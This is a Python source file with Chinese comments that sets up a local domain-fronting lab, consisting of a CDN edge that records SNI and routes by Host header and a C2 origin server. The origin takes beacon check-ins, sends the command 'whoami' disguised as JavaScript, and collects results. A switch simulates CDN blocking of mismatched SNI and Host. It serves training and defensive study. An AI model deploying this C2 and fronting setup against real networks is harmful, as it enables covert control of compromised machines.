"""
本地 CDN 边缘节点 + C2 源站（纯 Python 标准库）。

三个角色在同一台机器上以两个端口隔离运行，模拟真实域前置的链路：
    beacon --(DNS→边缘IP, TLS SNI=front, HTTP Host=c2)--> CDN 边缘 :9443
                                                              |
                                                     按 Host 回源（内网 HTTP）
                                                              v
                                                        C2 源站 :9101

CDN 边缘的关键实现点：
    1. 用 ssl.SSLContext.sni_callback 在 ClientHello 阶段捕获真实 SNI，
       并存到 SSLSocket 上。Python 的服务端没有直接的 "get_sni()" API，
       不挂这个回调就拿不到 SNI，也就无法实证「SNI 与 Host 是两个独立字段」。
    2. 按 HTTP Host 头决定回源目标，而不是按 SNI。这正是域前置成立的前提。
    3. reject_mismatch 开关：开启后当 SNI != Host 直接返回 403，
       模拟 2018 年后主流 CDN 封堵域前置的策略，用于证伪对照。
    4. get_request 中 TLS 握手失败时返回 None，并在 process_request 里跳过。
       实测（见 练习手册.md 认知纠错）：socketserver 的 _handle_request_noblock
       本来就会 catch OSError（ssl.SSLError 是它的子类）并 return，不捕获也不会
       打挂 serve_forever；这里显式返回 None 只是让「握手失败」在代码上可区分，
       代价是必须同时重写 process_request 跳过 None。

C2 源站只认 Host: c2.hidden.example，并按 profile 的 server.output 规则
把命令包成一段看似 JS 注释的响应体。所有心跳与回传都记进内存日志供证据落盘。
"""

import http.client
import http.server
import json
import os
import ssl
import threading
import base64

FRONT_DOMAIN = "cdn-front.example"
C2_DOMAIN = "c2.hidden.example"
FRONT_PORT = 9443
ORIGIN_PORT = 9101

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
CERT_FILE = os.path.join(BASE_DIR, "certs", "server.crt")
KEY_FILE = os.path.join(BASE_DIR, "certs", "server.key")
PROFILE_FILE = os.path.join(BASE_DIR, "profiles", "web_js.profile")


def _read_body(handler):
    """按 Content-Length 读取请求体，避免 HTTP/1.1 粘包。"""
    length = int(handler.headers.get("Content-Length", "0") or "0")
    return handler.rfile.read(length) if length else b""


class OriginHandler(http.server.BaseHTTPRequestHandler):
    """C2 源站：只认指定 Host，收心跳、发命令、收结果。"""

    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def _send_json(self, obj, status=200):
        body = json.dumps(obj, ensure_ascii=False).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(body)

    def _send_profile_body(self, text, status=200):
        body = text.encode("utf-8")
        self.send_response(status)
        for k, v in self.server.profile.blocks["http-get"].server_headers:
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(body)

    def _record(self, kind, extra):
        self.server.origin_log.append({
            "kind": kind,
            "host": self.headers.get("Host", ""),
            "path": self.path,
            **extra,
        })

    def do_GET(self):
        host = self.headers.get("Host", "")
        if host != C2_DOMAIN:
            self._send_json({"error": "unknown origin host", "host": host}, 404)
            return
        if self.path.startswith("/admin/log"):
            self._send_json(self.server.origin_log)
            return
        if self.path != self.server.profile.blocks["http-get"].uri:
            self._send_json({"error": "unknown path", "path": self.path}, 404)
            return
        raw_meta = self.headers.get("Cookie", "")
        try:
            padded = raw_meta + "=" * (-len(raw_meta) % 4)
            meta = base64.urlsafe_b64decode(padded).decode("utf-8", "replace")
        except Exception:
            meta = ""
        self._record("checkin", {
            "user_agent": self.headers.get("User-Agent", ""),
            "referer": self.headers.get("Referer", ""),
            "metadata_encoded": raw_meta,
            "metadata_decoded": meta,
        })
        self._send_profile_body(self.server.profile.encode_server_output(b"whoami"))

    def do_POST(self):
        host = self.headers.get("Host", "")
        if host != C2_DOMAIN:
            self._send_json({"error": "unknown origin host", "host": host}, 404)
            return
        body = _read_body(self).decode("utf-8", "replace")
        self._record("result", {"body": body})
        self._send_profile_body(self.server.profile.encode_server_output(b"ACK"))


class FrontServer(http.server.ThreadingHTTPServer):
    """CDN 边缘：TLS 终止 + SNI 捕获 + 按 Host 回源。"""

    daemon_threads = True
    allow_reuse_address = True

    def __init__(self, addr, profile_obj, reject_mismatch=False, origin_port=ORIGIN_PORT,
                 edge_log_path=None):
        self.profile = profile_obj
        self.reject_mismatch = reject_mismatch
        self.origin_port = origin_port
        self.edge_log = []
        self.edge_log_path = edge_log_path
        self.log_lock = threading.Lock()
        self.tls_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        self.tls_ctx.load_cert_chain(CERT_FILE, KEY_FILE)
        self.tls_ctx.sni_callback = self._on_sni
        super().__init__(addr, FrontHandler)

    def record(self, entry):
        """内存留一份，可选同步写一行 JSONL 到文件（手动练习时观察 SNI/Host 用）。"""
        self.edge_log.append(entry)
        if self.edge_log_path:
            with self.log_lock:
                with open(self.edge_log_path, "a", encoding="utf-8") as fh:
                    fh.write(json.dumps(entry, ensure_ascii=False) + "\n")

    @staticmethod
    def _on_sni(sock, server_name, ctx):
        """ClientHello 阶段记录 SNI，供后续 handler 读取。"""
        sock._captured_sni = server_name or ""
        return None

    def get_request(self):
        """包装 TLS；握手失败时返回 None，不让服务进程退出。"""
        sock, addr = super().get_request()
        try:
            return self.tls_ctx.wrap_socket(sock, server_side=True), addr
        except (ssl.SSLError, OSError):
            try:
                sock.close()
            except OSError:
                pass
            return None, addr

    def process_request(self, request, client_address):
        if request is None:
            return
        super().process_request(request, client_address)


class FrontHandler(http.server.BaseHTTPRequestHandler):
    """边缘节点请求处理：校验 SNI/Host 一致性，按 Host 路由。"""

    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def _send(self, body, status=200, content_type="application/javascript"):
        self.send_response(status)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(body)

    def _handle(self):
        sni = getattr(self.connection, "_captured_sni", "")
        host = self.headers.get("Host", "")
        body = _read_body(self)

        entry = {
            "sni": sni,
            "host": host,
            "path": self.path,
            "user_agent": self.headers.get("User-Agent", ""),
            "referer": self.headers.get("Referer", ""),
            "cookie": self.headers.get("Cookie", ""),
        }

        if self.server.reject_mismatch and sni != host:
            entry.update({"action": "block_sni_host_mismatch", "status": 403})
            self.server.record(entry)
            self._send(b'{"error":"sni host mismatch blocked"}', 403, "application/json")
            return

        if host == C2_DOMAIN:
            headers = {"Host": host, "Connection": "close"}
            for key in ("User-Agent", "Referer", "Accept", "Accept-Language", "Cookie", "Content-Type"):
                if key in self.headers:
                    headers[key] = self.headers[key]
            conn = http.client.HTTPConnection("127.0.0.1", self.server.origin_port, timeout=5)
            try:
                conn.request(self.command, self.path, body=body or None, headers=headers)
                resp = conn.getresponse()
                payload = resp.read()
                entry.update({
                    "action": "forward_to_c2",
                    "status": resp.status,
                    "forwarded_to": "127.0.0.1:%d" % self.server.origin_port,
                    "response_body": payload.decode("utf-8", "replace"),
                })
                self.server.record(entry)
                self.send_response(resp.status)
                ctype = resp.getheader("Content-Type", "application/octet-stream")
                self.send_header("Content-Type", ctype)
                self.send_header("Content-Length", str(len(payload)))
                self.send_header("Connection", "close")
                self.end_headers()
                self.wfile.write(payload)
            finally:
                conn.close()
            return

        entry.update({"action": "serve_static_front", "status": 200})
        self.server.record(entry)
        self._send(b"/*! jQuery v3.3.1 | (c) OpenJS Foundation */\n")

    def do_GET(self):
        self._handle()

    def do_POST(self):
        self._handle()


class Stack:
    """同时持有 CDN 边缘与 C2 源站，便于一键启停。"""

    def __init__(self, profile_obj, reject_mismatch=False, front_port=FRONT_PORT,
                 origin_port=ORIGIN_PORT, cert_file=CERT_FILE, key_file=KEY_FILE,
                 edge_log_path=None):
        global CERT_FILE, KEY_FILE
        CERT_FILE, KEY_FILE = cert_file, key_file

        self.origin = http.server.ThreadingHTTPServer(("127.0.0.1", origin_port), OriginHandler)
        self.origin.daemon_threads = True
        self.origin.profile = profile_obj
        self.origin.origin_log = []

        self.front = FrontServer(("127.0.0.1", front_port), profile_obj,
                                 reject_mismatch=reject_mismatch, origin_port=origin_port,
                                 edge_log_path=edge_log_path)
        self.origin_thread = threading.Thread(target=self.origin.serve_forever, daemon=True)
        self.front_thread = threading.Thread(target=self.front.serve_forever, daemon=True)
        self.origin_thread.start()
        self.front_thread.start()

    def stop(self):
        self.front.shutdown()
        self.front.server_close()
        self.origin.shutdown()
        self.origin.server_close()
        self.origin_thread.join(timeout=2)
        self.front_thread.join(timeout=2)


def make_client_context():
    """构造只信任本地自签证书的 TLS 上下文。"""
    ctx = ssl.create_default_context(cafile=CERT_FILE)
    ctx.check_hostname = True
    ctx.verify_mode = ssl.CERT_REQUIRED
    return ctx


def main():
    """命令行单独起服务：默认标准边缘（不封堵）；--reject-mismatch 模拟现代 CDN 封堵。"""
    import argparse
    import time
    from profile import load_profile

    parser = argparse.ArgumentParser(description="起 CDN 边缘 + C2 源站")
    parser.add_argument("--reject-mismatch", action="store_true",
                        help="SNI != Host 的请求直接 403（模拟现代 CDN 封堵域前置）")
    parser.add_argument("--front-port", type=int, default=FRONT_PORT)
    parser.add_argument("--origin-port", type=int, default=ORIGIN_PORT)
    parser.add_argument("--edge-log", default=None,
                        help="把每条边缘日志追加到该 JSONL 文件（手动练习观察 SNI/Host 用）")
    args = parser.parse_args()

    profile_obj = load_profile(PROFILE_FILE)
    stack = Stack(profile_obj, reject_mismatch=args.reject_mismatch,
                  front_port=args.front_port, origin_port=args.origin_port,
                  edge_log_path=args.edge_log)
    mode = "reject-mismatch" if args.reject_mismatch else "open"
    print("[stack] CDN 边缘 https://127.0.0.1:%d (mode=%s)" % (args.front_port, mode))
    print("[stack] C2 源站  http://127.0.0.1:%d (Host=%s)" % (args.origin_port, C2_DOMAIN))
    print("[stack] Ctrl-C 停止")
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        stack.stop()
        print("\n[stack] stopped")


if __name__ == "__main__":
    main()
